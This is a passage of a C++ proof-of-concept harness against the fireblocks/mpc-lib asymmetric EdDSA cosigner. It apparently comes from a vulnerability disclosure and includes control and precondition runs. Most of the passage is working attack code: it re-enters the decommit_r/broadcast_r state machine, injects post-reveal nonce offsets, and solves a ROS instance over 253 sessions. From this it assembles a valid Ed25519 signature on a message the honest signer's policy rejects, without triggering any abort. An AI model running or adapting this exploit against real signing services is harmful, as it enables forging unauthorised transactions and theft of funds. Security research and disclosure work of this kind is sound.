        ++_sign_requests;
        for (const auto& b : data.blocks)
            if (!_approved.count({b.data, b.path})) { ++_policy_rejections; throw cosigner_exception(cosigner_exception::REJECTED); }
    }
    void prepare_for_signing(const std::string&, const std::string) override {}
    void fill_eddsa_signing_info_from_metadata(std::vector<eddsa_signature_data>& info, const std::string&) const override
    {
        for (auto& i : info) i.flags = _keccak ? EDDSA_KECCAK : NONE;
    }

    bool backup_key(const std::string&, cosigner_sign_algorithm, const elliptic_curve256_scalar_t&, const cmp_key_metadata&, const auxiliary_keys&) override { return true; }
    void mark_key_setup_in_progress(const std::string&) const override {}
    void clear_key_setup_in_progress(const std::string&) const override {}
    bool is_client_id(uint64_t player_id) const override { return player_id == CLIENT_ID; }
    byte_vector_t encrypt_for_player(const uint64_t, const byte_vector_t& data, const std::optional<std::string>&) const override { return data; }
    byte_vector_t decrypt_message(const byte_vector_t& encrypted_data) const override { return encrypted_data; }

    // not reachable in this protocol
    void fill_signing_info_from_metadata(const std::string&, std::vector<uint32_t>&) const override { fatal("unexpected fill_signing_info_from_metadata"); }
    void fill_bam_signing_info_from_metadata(std::vector<bam_signing_properties>&, const std::string&) const override { fatal("unexpected fill_bam_signing_info_from_metadata"); }
    void fill_frost_signing_info_from_metadata(std::vector<frost_signing_properties>&, const std::string&) const override { fatal("unexpected fill_frost_signing_info_from_metadata"); }
    void derive_initial_share(const share_derivation_args&, cosigner_sign_algorithm, elliptic_curve256_scalar_t*) const override { fatal("unexpected derive_initial_share"); }

    std::set<std::pair<byte_vector_t, std::vector<uint32_t>>> _approved;   // what the owner actually approved
    bool _keccak = false;                                                   // EDDSA_KECCAK flag of the signing request
    int _sign_requests = 0, _policy_rejections = 0;

private:
    const uint64_t _id;
};

// ------------------------------------------------------------------ a protocol party ---------
struct Node
{
    Node(uint64_t id_, const char* name_, bool honest_) : id(id_), name(name_), honest(honest_), platform(id_), setup(platform, store) {}
    void make_server()
    {
        signing_store = std::make_unique<ServerStore>();
        server = std::make_unique<asymmetric_eddsa_cosigner_server>(platform, store, *signing_store);
    }
    // the same honest party with a stricter signing store (precondition run)
    void make_strict_server()
    {
        strict_signing_store = std::make_unique<ServerStore>(true);
        strict_server = std::make_unique<asymmetric_eddsa_cosigner_server>(platform, store, *strict_signing_store);
    }
    const uint64_t id;
    const char* const name;
    const bool honest;
    Platform platform;
    Store store;
    cmp_setup_service setup;
    std::unique_ptr<ServerStore> signing_store;                        // honest server only
    std::unique_ptr<asymmetric_eddsa_cosigner_server> server;          // honest server only
    std::unique_ptr<ServerStore> strict_signing_store;                 // same party, stricter store
    std::unique_ptr<asymmetric_eddsa_cosigner_server> strict_server;
    PartyStats st;
    int first_abort_round = 0;
};

// One call into the unmodified library that the PoC EXPECTS to succeed. For the honest party
// this is the abort counter: an abort = the call threw, or the library logged ERROR/FATAL.
template <class F>
static bool call(Node& n, const char* what, const char* note, F&& f)
{
    ++n.st.calls;
    g_party = n.name;
    g_echo = n.honest;
    g_err = g_fatal = g_validated = 0;
    g_in_call = true;
    bool ok = true;
    std::string why;
    try { f(); }
    catch (const cosigner_exception& e) { ok = false; why = e.what(); }
    catch (const std::exception& e) { ok = false; why = e.what(); }
    catch (...) { ok = false; why = "unknown exception"; }
    g_in_call = false;
    n.st.error_logs += g_err;
    n.st.fatal_logs += g_fatal;
    if (!ok)
    {
        ++n.st.aborts;
        if (!n.first_abort_round) n.first_abort_round = 1;
    }
    if (n.honest)
    {
        std::string line = fmt("      %-44s  %s", what, ok ? "ok" : "ABORT");
        if (!ok) line += fmt("   (%s; %d ERROR / %d FATAL log lines)", why.c_str(), g_err, g_fatal);
        else
        {
            if (g_validated) line += fmt("   library logged \"Signature validated\" for %d blocks", g_validated);
            if (g_err) line += fmt("   (%d ERROR log lines)", g_err);
            if (note && *note) line += std::string("   ") + note;
        }
        out("%s\n", line.c_str());
    }
    return ok;
}

// A deliberate negative probe that the PoC expects to be REJECTED. Not counted as an abort.
template <class F>
static bool probe(Node& n, const char* what, int* error_logs, F&& f)
{
    g_party = n.name;
    g_echo = false;
    g_err = g_fatal = 0;
    g_in_call = true;
    bool threw = false;
    std::string why;
    try { f(); }
    catch (const cosigner_exception& e) { threw = true; why = e.what(); }
    catch (const std::exception& e) { threw = true; why = e.what(); }
    catch (...) { threw = true; why = "unknown exception"; }
    g_in_call = false;
    if (error_logs) *error_logs = g_err + g_fatal;
    out("      %-44s  %s\n", what, threw ? fmt("REJECTED  (%s)", why.c_str()).c_str() : "ACCEPTED  <-- unexpected");
    return threw;
}

template <class F>
static bool probe(Node& n, const char* what, F&& f) { return probe(n, what, nullptr, f); }

// ------------------------------------------------------------------ conversion helpers ------
static Pt32 to_pt(const elliptic_curve_point& p) { Pt32 r{}; memcpy(r.data(), p.data, 32); return r; }
static elliptic_curve_point to_ec(const Pt32& p) { elliptic_curve_point e; memcpy(e.data, p.data(), 32); return e; }
static std::vector<elliptic_curve_point> to_ec(const std::vector<Pt32>& v)
{
    std::vector<elliptic_curve_point> r;
    r.reserve(v.size());
    for (const auto& p : v) r.push_back(to_ec(p));
    return r;
}
static std::vector<Pt32> to_pt(const std::vector<elliptic_curve_point>& v)
{
    std::vector<Pt32> r;
    r.reserve(v.size());
    for (const auto& p : v) r.push_back(to_pt(p));
    return r;
}

// Public BIP-32 data for a path: additive tweak Delta and derived key Q = PK + Delta * G.
// (Same library call the server's derivation_key_delta() makes, with private key 0.)
static void derive_public(const uint8_t* PK, const HDChaincode& chaincode, const std::vector<uint32_t>& path, Sc32& delta, Pt32& Q)
{
    if (path.empty())
    {
        delta = Sc32{};
        memcpy(Q.data(), PK, 32);
        return;
    }
    MUST(path.size() == BIP44_PATH_LENGTH, "path length");
    PrivKey d{}, zero{};
    PubKey q{};
    MUST(derive_private_and_public_keys(g_alg.get(), d, q, PK, zero, chaincode, path.data(), (uint32_t)path.size()) == HD_DERIVE_SUCCESS, "derive_private_and_public_keys");
    memcpy(delta.data(), d, 32);
    memcpy(Q.data(), q, 32);
}

static bool openssl_ed25519_verify(const Pt32& Q, const uint8_t* msg, size_t len, const uint8_t sig[64])
{
    EVP_PKEY* raw = EVP_PKEY_new_raw_public_key(EVP_PKEY_ED25519, nullptr, Q.data(), 32);
    MUST(raw != nullptr, "EVP_PKEY_new_raw_public_key");
    EVP_MD_CTX* md = EVP_MD_CTX_new();
    const bool ok = md && EVP_DigestVerifyInit(md, nullptr, nullptr, nullptr, raw) == 1 && EVP_DigestVerify(md, sig, 64, msg, len) == 1;
    EVP_MD_CTX_free(md);
    EVP_PKEY_free(raw);
    return ok;
}

// ------------------------------------------------------------------ stock CMP keygen ---------
static void stock_keygen(const std::string& kid, const std::vector<Node*>& nodes, std::map<uint64_t, std::string>& pubkeys)
{
    std::vector<uint64_t> ids;
    for (auto* n : nodes) ids.push_back(n->id);
    std::map<uint64_t, commitment> commits;
    bool ok = true;
    for (auto* n : nodes)
    {
        commitment c;
        if (call(*n, "generate_setup_commitments", "", [&] { n->setup.generate_setup_commitments(kid, TENANT_ID, EDDSA_ED25519, ids, (uint8_t)ids.size(), 0, {}, c); })) commits[n->id] = c;
        else ok = false;
    }
    std::map<uint64_t, setup_decommitment> decs;
    for (auto* n : nodes) if (ok)
    {
        setup_decommitment d;
        if (call(*n, "store_setup_commitments", "", [&] { n->setup.store_setup_commitments(kid, commits, (uint32_t)MPC_PROTOCOL_VERSION, d); })) decs[n->id] = d;
        else ok = false;
    }
    std::map<uint64_t, setup_zk_proofs> proofs;
    for (auto* n : nodes) if (ok)
    {
        setup_zk_proofs p;
        if (call(*n, "generate_setup_proofs", "", [&] { n->setup.generate_setup_proofs(kid, decs, p); })) proofs[n->id] = p;
        else ok = false;
    }
    std::map<uint64_t, std::map<uint64_t, byte_vector_t>> plf;
    for (auto* n : nodes) if (ok)
    {
        std::map<uint64_t, byte_vector_t> m;
        if (call(*n, "verify_setup_proofs", "", [&] { n->setup.verify_setup_proofs(kid, proofs, m); })) plf[n->id] = m;
        else ok = false;
    }
    for (auto* n : nodes) if (ok)
    {
        std::string pk;
        cosigner_sign_algorithm a = ECDSA_SECP256K1;
        if (call(*n, "create_secret", "", [&] { n->setup.create_secret(kid, plf, pk, a); })) pubkeys[n->id] = pk;
    }
}

// ------------------------------------------------------------------ attack -------------------
struct Target
{
    const char* label;
    std::vector<uint8_t> message;
    std::vector<uint32_t> path;     // empty = master key
    bool keccak = false;
};

// ATTACK            : the full attack
// CONTROL_NO_REENTRY: the causal control — the SAME transaction with the re-entry left out
// STRICT_STORE      : the precondition run — the re-entry attempted against a store that
//                     permanently refuses a second commitments store for a txid
enum RunMode { ATTACK, CONTROL_NO_REENTRY, STRICT_STORE };

struct RunResult
{
    bool reentry_ok = false, injected_ok = false, si_ok = false, finished_ok = false, honest_zero_aborts = false;
    bool reduces_ok = false, ros_ok = false, forged_openssl = false, forged_lib = false, policy_rejects = false, probes_rejected = false;
    bool keccak = false, reentry = true, bailed = false;
    int mode = ATTACK;
    int chosen_matches = 0;          // blocks where A's actual challenge equals one the adversary prepared
    double ros_ms = 0;
    int honest_calls = 0, sign_requests = 0, slots_consumed = 0, commitment_stores = 0;
    std::string label, sig_hex, target_hex, target_addr;
};

struct Coalition     // everything B and C know: their own shares and their own nonces
{
    Sc32 x_b{}, x_c{};
    std::vector<Sc32> k_c;
    std::vector<Pt32> R_c;
};

static RunResult run_attack(Node& A, const Coalition& co, const std::string& key_id, const uint8_t* PK, const Pt32& X_A, const HDChaincode& chaincode,
                            uint32_t start_index, const Target& t, int run_no, RunMode mode)
{
    RunResult r;
    r.keccak = t.keccak;
    r.mode = mode;
    r.reentry = mode == ATTACK;
    r.label = t.label;
    // which of the honest party's two server instances (same key, same platform) this run drives
    asymmetric_eddsa_cosigner_server& S = mode == STRICT_STORE ? *A.strict_server : *A.server;
    ServerStore& SS = mode == STRICT_STORE ? *A.strict_signing_store : *A.signing_store;
    const bool reentry = mode == ATTACK;
    const size_t n = ROS_BLOCKS;
    const std::string txid = "f19-run-" + std::to_string(run_no) + "-txid";
    const std::set<uint64_t> players_ids{CLIENT_ID, SERVER_A, SERVER_B};
    std::set<std::string> players_str;
    for (uint64_t id : players_ids) players_str.insert(std::to_string(id));
    A.platform._keccak = t.keccak;
    const PartyStats before = A.st;
    const int loads_before = SS.presign_loads();
    const int sign_before = A.platform._sign_requests;
    const Big inv3 = inv(big(3));

    // If an ordinary protocol step does not behave the way the stock library does, the run cannot
    // continue. That is reported as a FAILED check (exit code 1), never as a harness error.
    const auto bail = [&](const char* what) {
        record("run " + std::to_string(run_no) + ": ordinary protocol step '" + what + "' did not succeed on the honest party - this run cannot continue", false);
        r.bailed = true;
        r.honest_calls = A.st.calls - before.calls;
        r.honest_zero_aborts = false;
        return r;
    };

    out("\n--- run %d: %s ---\n", run_no, t.label);

    // (1) what the owner of the honest server approves: n benign blocks on the approved account
    signing_data data;
    memcpy(data.chaincode, chaincode, sizeof(HDChaincode));
    A.platform._approved.clear();
    std::vector<std::vector<uint8_t>> msg(n);
    for (size_t j = 0; j < n; ++j)
    {
        signing_block_data blk;
        msg[j].resize(32);
        const std::string s = "F-19 benign block " + std::to_string(j) + " of " + txid;
        SHA256((const uint8_t*)s.data(), s.size(), msg[j].data());
        blk.data = msg[j];
        blk.path = APPROVED_PATH;
        data.blocks.push_back(blk);
        A.platform._approved.insert({blk.data, blk.path});
    }

    // (2) round 1 — A samples its nonces and commits to them
    std::vector<eddsa_commitment> commits_a;
    std::vector<elliptic_curve_point> rs0;
    bool ok = call(A, "R1 eddsa_sign_offline", "policy approved 253 benign blocks (on_start_signing called once)",
                   [&] { S.eddsa_sign_offline(key_id, txid, data, "", players_str, players_ids, start_index, commits_a, rs0); });
    if (!(ok && commits_a.size() == n)) return bail("eddsa_sign_offline");

    // (3) pass #1 — the ordinary commit-before-reveal round
    std::vector<Sc32> k_b1(n);
    std::vector<Pt32> R_b1(n);
    std::map<uint64_t, std::vector<eddsa_commitment>> com1;
    for (size_t j = 0; j < n; ++j)
    {
        rand_sc(k_b1[j]);
        gen_mul(R_b1[j], k_b1[j]);
        com1[SERVER_B].push_back(commit_to_r(txid, (uint32_t)(j + start_index), SERVER_B, R_b1[j]));
    }
    com1[SERVER_A] = commits_a;                       // A's own commitments: public values A gave its peers in round 1
    std::vector<elliptic_curve_point> ra_ec;
    ok = call(A, "R2 decommit_r  #1", "A reveals all 253 nonces R_A,j = k_A,j * G",
              [&] { S.decommit_r(txid, com1, ra_ec); });
    if (!(ok && ra_ec.size() == n)) return bail("decommit_r #1");
    const std::vector<Pt32> R_a = to_pt(ra_ec);

    const bool p1 = probe(A, "probe: decommit_r again, back-to-back", [&] { std::vector<elliptic_curve_point> x; S.decommit_r(txid, com1, x); });

    std::map<uint64_t, std::vector<elliptic_curve_point>> pr1;
    pr1[SERVER_A] = ra_ec;
    pr1[SERVER_B] = to_ec(R_b1);
    std::vector<elliptic_curve_point> r1_out;
    uint64_t send_to = 0;
    ok = call(A, "R3 broadcast_r #1", "A stores R'_j = R_A,j + R_B1,j",
              [&] { S.broadcast_r(txid, pr1, r1_out, send_to); });
    if (!(ok && r1_out.size() == n)) return bail("broadcast_r #1");
    const std::vector<Pt32> R1p = to_pt(r1_out);
    const bool commitments_gone = !SS.has_commitments(txid);
    out("          -> after broadcast_r, A's stored commitments for this txid: %s (L292 delete_commitments); signing data still alive: %s\n",
        commitments_gone ? "DELETED" : "present", SS.has_signing_data(txid) ? "yes" : "no");

    if (mode == STRICT_STORE)
    {
        out("      (precondition run: this store PERMANENTLY refuses a second commitments store for a txid, stricter than the repo's own mock)\n");
        std::map<uint64_t, std::vector<eddsa_commitment>> com2;
        for (size_t j = 0; j < n; ++j)
        {
            com2[SERVER_A].push_back(commit_to_r(txid, (uint32_t)(j + start_index), SERVER_A, R1p[j]));
            com2[SERVER_B].push_back(commit_to_r(txid, (uint32_t)(j + start_index), SERVER_B, R_b1[j]));
        }
        int err1 = 0, err2 = 0;
        const bool refused = probe(A, "R2 decommit_r  #2  (AFTER broadcast_r)", &err1, [&] { std::vector<elliptic_curve_point> x; S.decommit_r(txid, com2, x); });
        const bool refused2 = probe(A, "R3 broadcast_r #2", &err2, [&] { std::vector<elliptic_curve_point> x; uint64_t s; S.broadcast_r(txid, pr1, x, s); });
        bool unchanged = true;
        for (size_t j = 0; j < n; ++j)
        {
            Pt32 cur{};
            if (!SS.stored_R(txid, j, cur) || cur != R1p[j]) unchanged = false;
        }
        const std::string tag = "precondition run " + std::to_string(run_no) + ": ";
        record(tag + "a store that permanently refuses a second commitments store for a txid blocks the re-entry (both calls refused)",
               refused && refused2);
        // decommit_r verifies "my" commitment (L221) BEFORE calling store_commitments (L229). A failed
        // L221 would have thrown "Invalid parameter" after an ERROR log line; what was thrown is the
        // store's "Invalid transaction id" with 0 ERROR/FATAL lines, i.e. the library's own check passed.
        record(tag + "the library has no check of its own: decommit_r accepted the forged re-commitment to the already-mutated R;\n"
                     "             only the store's refusal (\"Invalid transaction id\", 0 ERROR/FATAL log lines) stopped it",
               err1 == 0 && err2 == 0);
        record(tag + "A's stored R is unchanged (still R'_j = R_A,j + R_B1,j): nothing was injected, so no forgery can follow", unchanged);
        r.honest_calls = A.st.calls - before.calls;
        r.sign_requests = A.platform._sign_requests - sign_before;
        r.honest_zero_aborts = A.st.aborts == before.aborts && A.st.error_logs == before.error_logs && A.st.fatal_logs == before.fatal_logs;
        return r;
    }
    const bool p2 = probe(A, "probe: broadcast_r again, back-to-back", [&] { std::vector<elliptic_curve_point> x; uint64_t s; S.broadcast_r(txid, pr1, x, s); });

    // (4) adversary offline: ROS. Two candidate offsets per block; the challenge A will compute
    //     is known in advance because A's nonce is already revealed and the offsets are ours.
    const auto t0 = std::chrono::steady_clock::now();
    std::vector<Pt32> Q(n), R0(n), R1(n), agg(n);
    std::vector<Sc32> d_full(n), d_split(n), r0(n), r1(n);
    std::vector<Big> c0(n), c1(n), rho(n);
    for (size_t j = 0; j < n; ++j)
    {
        derive_public(PK, chaincode, APPROVED_PATH, d_full[j], Q[j]);
        d_split[j] = to_be(mul(bn_be(d_full[j]), inv3).p);                 // per-party share of the tweak (split_factor = 3)
        add_pt(agg[j], R1p[j], co.R_c[start_index + j]);                   // A's stored R' + client's R
        for (;;)
        {
            rand_sc(r0[j]);
            gen_mul(R0[j], r0[j]);
            rand_sc(r1[j]);
            gen_mul(R1[j], r1[j]);
            Pt32 rj0{}, rj1{};
            add_pt(rj0, agg[j], R0[j]);
            add_pt(rj1, agg[j], R1[j]);
            c0[j] = bn_le(hram(rj0, Q[j], msg[j].data(), msg[j].size(), t.keccak));
            c1[j] = bn_le(hram(rj1, Q[j], msg[j].data(), msg[j].size(), t.keccak));
            if (BN_cmp(c0[j].p, c1[j].p) != 0) break;                     // need two distinct challenges
        }
        rho[j] = mul(pow2((int)j), inv(sub(c1[j], c0[j])));                // rho_j = 2^j / (c_{j,1} - c_{j,0})
    }
    // the forgery target
    Sc32 d_star{};
    Pt32 Q_star{};
    derive_public(PK, chaincode, t.path, d_star, Q_star);
    Pt32 R_star{};
    for (size_t j = 0; j < n; ++j)
    {
        Pt32 term{};
        mul_pt(term, R_a[j], to_be(rho[j].p));                             // R* = sum rho_j * R_A,j  (A's revealed nonces only)
        if (j == 0) R_star = term;
        else { Pt32 s{}; add_pt(s, R_star, term); R_star = s; }
    }
    const Big c_star = bn_le(hram(R_star, Q_star, t.message.data(), t.message.size(), t.keccak));
    Big acc = big(0);
    for (size_t j = 0; j < n; ++j) acc = add(acc, mul(rho[j], c0[j]));
    const Big v = sub(c_star, acc);                                        // in [0, L)  =>  at most 253 bits
    MUST(BN_num_bits(v.p) <= 253, "v too large");
    std::vector<bool> bit(n);
    for (size_t j = 0; j < n; ++j) bit[j] = BN_is_bit_set(v.p, (int)j) != 0;
    Big chk = big(0);
    for (size_t j = 0; j < n; ++j) chk = add(chk, mul(rho[j], bit[j] ? c1[j] : c0[j]));
    r.ros_ok = BN_cmp(chk.p, c_star.p) == 0;
    r.ros_ms = std::chrono::duration<double, std::milli>(std::chrono::steady_clock::now() - t0).count();
    out("      adversary offline: ROS over %zu sessions in %.3f ms;  sum_j rho_j * c_j == c* (mod L): %s\n", n, r.ros_ms, r.ros_ok ? "yes" : "NO");

    // (5) pass #2 — the state-machine re-entry (skipped in the control run)
    std::vector<Pt32> R2(n), stored(n);
    if (reentry)
    {
        std::map<uint64_t, std::vector<eddsa_commitment>> com2;
        for (size_t j = 0; j < n; ++j)
        {
            R2[j] = bit[j] ? R1[j] : R0[j];
            com2[SERVER_A].push_back(commit_to_r(txid, (uint32_t)(j + start_index), SERVER_A, R1p[j]));   // forgeable: public hash of public data
            com2[SERVER_B].push_back(commit_to_r(txid, (uint32_t)(j + start_index), SERVER_B, R2[j]));
        }
        std::vector<elliptic_curve_point> ra2;
        r.reentry_ok = call(A, "R2 decommit_r  #2  (AFTER broadcast_r)", "<== STATE-MACHINE RE-ENTRY ACCEPTED for the same txid",
                            [&] { S.decommit_r(txid, com2, ra2); });
        if (!r.reentry_ok)
        {
            // The library refused the re-entry: this build does not exhibit the bug. Reported as a
            // FAILED check (exit code 1), not as a harness error.
            record("run " + std::to_string(run_no) + ": honest party accepted decommit_r AFTER broadcast_r on the same txid (no abort)", false);
            out("      (the re-entry was REJECTED: this build does not exhibit the bug — nothing is injected and no forgery can follow)\n");
            r.honest_calls = A.st.calls - before.calls;
            r.sign_requests = A.platform._sign_requests - sign_before;
            return r;
        }

        std::map<uint64_t, std::vector<elliptic_curve_point>> pr2;
        pr2[SERVER_A] = r1_out;
        pr2[SERVER_B] = to_ec(R2);
        std::vector<elliptic_curve_point> r2_out;
        ok = call(A, "R3 broadcast_r #2", "<== post-reveal nonce offsets added to A's stored R",
                  [&] { S.broadcast_r(txid, pr2, r2_out, send_to); });
        if (!(ok && r2_out.size() == n)) return bail("broadcast_r #2");
        stored = to_pt(r2_out);
        r.injected_ok = true;
        for (size_t j = 0; j < n; ++j)
        {
            Pt32 want{};
            add_pt(want, R1p[j], R2[j]);
            if (want != stored[j]) r.injected_ok = false;
        }
    }
    else
    {
        out("      (control: NO re-entry. A's stored R stays R'_j = R_A,j + R_B1,j, exactly as the honest protocol intends)\n");
        stored = R1p;
    }
    r.commitment_stores = SS.commitment_stores(txid);

    // (6) round 4 — the client's partial signatures, then the ONLY broadcast_si call
    std::vector<eddsa_signature> partials(n);
    std::vector<Sc32> c_j(n), s_c(n), cle_j(n);
    std::vector<Pt32> total(n);
    for (size_t j = 0; j < n; ++j)
    {
        add_pt(total[j], stored[j], co.R_c[start_index + j]);                // what A will hash: its stored R + client's R
        cle_j[j] = hram(total[j], Q[j], msg[j].data(), msg[j].size(), t.keccak);   // A's ACTUAL challenge
        c_j[j] = le_to_be(cle_j[j]);
        {
            const Big actual = bn_le(cle_j[j]);
            if (BN_cmp(actual.p, (bit[j] ? c1[j] : c0[j]).p) == 0) ++r.chosen_matches;
        }
        s_c[j] = le_to_be(mul_add_le(cle_j[j], be_to_le(add_be(co.x_c, d_split[j])), be_to_le(co.k_c[start_index + j])));
        memcpy(partials[j].R, co.R_c[start_index + j].data(), 32);
        memcpy(partials[j].s, s_c[j].data(), 32);
    }
    std::vector<eddsa_signature> sigs_a;
    std::set<uint64_t> send_set;
    bool final_sig = true;
    r.si_ok = call(A, "R4 broadcast_si  (the only call)", "253 presigning slots consumed exactly once",
                   [&] { S.broadcast_si(txid, CLIENT_ID, (uint32_t)MPC_PROTOCOL_VERSION, partials, sigs_a, send_set, final_sig); });
    if (!(r.si_ok && !final_sig && sigs_a.size() == n)) return bail("broadcast_si");

    // what A released: s_out = s_A + s_C (A has the smallest server id, so the library folds the
    // client's s into A's). Stripping the coalition's own terms leaves k_A,j + c_j * x_A.
    std::vector<Big> st(n);
    r.reduces_ok = true;
    for (size_t j = 0; j < n; ++j)
    {
        Sc32 s_out{};
        memcpy(s_out.data(), sigs_a[j].s, 32);
        st[j] = sub(sub(bn_be(s_out), bn_be(s_c[j])), mul(bn_be(c_j[j]), bn_be(d_split[j])));
        Pt32 lhs{}, rhs{}, cxa{};
        gen_mul(lhs, to_be(st[j].p));
        mul_pt(cxa, X_A, c_j[j]);
        add_pt(rhs, R_a[j], cxa);
        if (lhs != rhs) r.reduces_ok = false;
        if (memcmp(sigs_a[j].R, total[j].data(), 32) != 0) r.reduces_ok = false;
    }

    // (7) assemble the forgery:  s* = sum_j rho_j * (k_A,j + c_j * x_A) + c* * (x_B + x_C + Delta*)
    Big s_star = big(0);
    for (size_t j = 0; j < n; ++j) s_star = add(s_star, mul(rho[j], st[j]));
    s_star = add(s_star, mul(c_star, add(add(bn_be(co.x_b), bn_be(co.x_c)), bn_be(d_star))));
    uint8_t sig[64];
    memcpy(sig, R_star.data(), 32);
    const Sc32 s_le = to_le(s_star.p);
    memcpy(sig + 32, s_le.data(), 32);
    r.sig_hex = hex(sig, 64);
    r.target_hex = hex(Q_star);
    r.target_addr = base58(Q_star.data(), 32);
    if (!t.keccak) r.forged_openssl = openssl_ed25519_verify(Q_star, t.message.data(), t.message.size(), sig);
    r.forged_lib = ed25519_verify(g_ed.get(), t.message.data(), t.message.size(), sig, Q_star.data(), t.keccak ? 1 : 0) == 1;

    // (8) the session ends normally on the honest party: B's partial signatures are consistent,
    //     so A's own final verification passes for all approved blocks and it finalizes.
    std::map<uint64_t, std::vector<eddsa_signature>> ps;
    ps[SERVER_A] = sigs_a;
    ps[SERVER_B].resize(n);
    for (size_t j = 0; j < n; ++j)
    {
        const Sc32 k_tot = reentry ? add_be(k_b1[j], bit[j] ? r1[j] : r0[j]) : k_b1[j];   // matches the R A actually stores
        const Sc32 s_b = le_to_be(mul_add_le(cle_j[j], be_to_le(add_be(co.x_b, d_split[j])), be_to_le(k_tot)));
        memcpy(ps[SERVER_B][j].R, sigs_a[j].R, 32);
        memcpy(ps[SERVER_B][j].s, s_b.data(), 32);
    }
    std::vector<eddsa_signature> finals;
    r.finished_ok = call(A, "R5 get_eddsa_signature", "A validated every approved signature and finalized the session",
                         [&] { S.get_eddsa_signature(txid, ps, finals); });
    r.finished_ok = r.finished_ok && finals.size() == n;

    // (9) accounting on the honest party
    r.honest_calls = A.st.calls - before.calls;
    r.sign_requests = A.platform._sign_requests - sign_before;
    r.slots_consumed = SS.presign_loads() - loads_before;
    r.honest_zero_aborts = A.st.aborts == before.aborts && A.st.error_logs == before.error_logs && A.st.fatal_logs == before.fatal_logs;
    r.probes_rejected = p1 && p2;

    // would the honest party have approved the forged request? (its policy hook, called directly)
    signing_data forged;
    memcpy(forged.chaincode, chaincode, sizeof(HDChaincode));
    signing_block_data blk;
    blk.data = t.message;
    blk.path = t.path;
    forged.blocks.push_back(blk);
    try { A.platform.on_start_signing(key_id, txid + "-forged", forged, "", {}, platform_service::MULTI_ROUND_SIGNATURE); }
    catch (const cosigner_exception& e) { r.policy_rejects = e.error_code() == cosigner_exception::REJECTED; }

    const std::string tag = (reentry ? "run " : "control (no re-entry) ") + std::to_string(run_no) + ": ";
    if (reentry)
    {
        record(tag + "honest party accepted decommit_r AFTER broadcast_r on the same txid (no abort)", r.reentry_ok && commitments_gone);
        record(tag + "broadcast_r #2 accepted: post-reveal nonce offsets injected into A's stored R (commitments stored twice for one txid)",
               r.injected_ok && r.commitment_stores == 2);
    }
    else
    {
        record(tag + "the ordinary flow: commitments stored once for the txid, no re-entry attempted", r.commitment_stores == 1);
        record(tag + "no adaptive choice: A's actual challenge equals neither prepared challenge in all " + std::to_string(n) + " blocks",
               r.chosen_matches == 0);
    }
    record(tag + "broadcast_si was called exactly once and succeeded; " + std::to_string(n) + " presigning slots consumed exactly once",
           r.si_ok && r.slots_consumed == (int)n);
    record(tag + "honest party: 0 exceptions and 0 ERROR/FATAL library log lines over the whole run (" + std::to_string(r.honest_calls) + " calls)",
           r.honest_zero_aborts);
    record(tag + "honest party ended the session normally: its own verification accepted all " + std::to_string(n) + " approved signatures", r.finished_ok);
    record(tag + "what A released reduces to k_A,j + c_j * x_A for all " + std::to_string(n) + " blocks", r.reduces_ok);
    record(tag + "ROS relation holds: sum_j rho_j * c_j == c* (mod L)", r.ros_ok);
    // OpenSSL cannot verify the non-standard EDDSA_KECCAK variant, so for that run there is no
    // independent verifier and no OpenSSL check is recorded.
    if (reentry)
    {
        if (!t.keccak)
            record(tag + "FORGERY: valid RFC 8032 Ed25519 signature on the unapproved message — OpenSSL EVP_DigestVerify (independent of mpc-lib)",
                   r.forged_openssl);
        record(tag + "FORGERY: signature accepted by mpc-lib's ed25519_verify" +
                   std::string(t.keccak ? " (EDDSA_KECCAK variant: mpc-lib's verifier is the only one that exists for it)" : " (same signature)"),
               r.forged_lib);
        record(tag + "the forged (message, path) is NOT something the honest party approved (its policy REJECTS it)",
               r.policy_rejects && r.sign_requests == 1);
    }
    else
    {
        if (!t.keccak)
            record(tag + "the identical ROS assembly does NOT produce a signature: OpenSSL EVP_DigestVerify rejects it", !r.forged_openssl);
        record(tag + "mpc-lib's ed25519_verify rejects it too", !r.forged_lib);
    }
    record(tag + "the two replays the repo's own test asserts are still rejected (decommit_r->decommit_r, broadcast_r->broadcast_r)", r.probes_rejected);
    return r;
}

} // namespace

int main(int argc, char** argv)
{
    int only = 0;
    for (int i = 1; i < argc; ++i)
    {
        const std::string arg = argv[i];
        if (arg == "--verbose") g_verbose = true;
        else if (arg == "--only" && i + 1 < argc) only = atoi(argv[++i]);
        else
        {
            fprintf(stderr, "usage: %s [--only <1..6>] [--verbose]\n", argv[0]);
            return (arg == "--help" || arg == "-h") ? 0 : 2;
        }
    }

    if (only < 0 || only > 6)
    {
        fprintf(stderr, "usage: %s [--only <1..6>] [--verbose]\n", argv[0]);
        return 2;
    }

    cosigner_log_init(log_cb, nullptr);
    MUST(g_ed && g_alg && g_alg->point_size(g_alg.get()) == 32, "ed25519 contexts");
    MUST(base58((const uint8_t*)"hello world", 11) == "StV1DL6CwTryKyV", "base58 self-test");

    printf("==============================================================================================\n");
    printf(" asymmetric EdDSA: decommit_r -> broadcast_r re-entry  =>  ROS forgery with 0 aborts\n");
    printf(" target fireblocks/mpc-lib @ 00ae08b7 (unmodified)\n");
    printf(" honest server A = 11 (stock library) | malicious server B = 12 + malicious client C = %llu\n", (unsigned long long)CLIENT_ID);
    printf("==============================================================================================\n");

    const auto t_start = std::chrono::steady_clock::now();

    // ---- a genuine 3-of-3 CMP key, created by the stock keygen for all three parties
    const std::string key_id = "f19-poc-key";
    Node A(SERVER_A, "A", true), B(SERVER_B, "B", false), C(CLIENT_ID, "C", false);
    A.make_server();
    std::map<uint64_t, std::string> pubkeys;
    out("[setup] stock 3-of-3 CMP keygen — the calls the honest server A makes (B's and C's are omitted):\n");
    stock_keygen(key_id, {&A, &B, &C}, pubkeys);
    MUST(pubkeys.count(SERVER_A) == 1 && pubkeys.at(SERVER_A).size() == 32, "keygen failed");
    record("harness: stock 3-of-3 CMP keygen succeeds (players 11, 12, client); A never aborted", A.st.aborts == 0 && pubkeys.at(SERVER_A) == pubkeys.at(SERVER_B) && pubkeys.at(SERVER_A) == pubkeys.at(CLIENT_ID));
    A.st = PartyStats{};
    elliptic_curve256_point_t PK{};
    memcpy(PK, pubkeys.at(SERVER_A).data(), 32);
    Pt32 X_A{};
    {
        cmp_key_metadata md;
        MUST(A.store.metadata_at_rest(key_id, md) && md.n == 3 && md.t == 3, "metadata");
        memcpy(X_A.data(), md.players_info.at(SERVER_A).public_share.data, 32);
    }
    printf(" master public key PK = %s   (base58 %s)\n", hex((const uint8_t*)PK, 32).c_str(), base58(PK, 32).c_str());

    // ---- the coalition's own material: nothing but B's and C's own shares
    Coalition co;
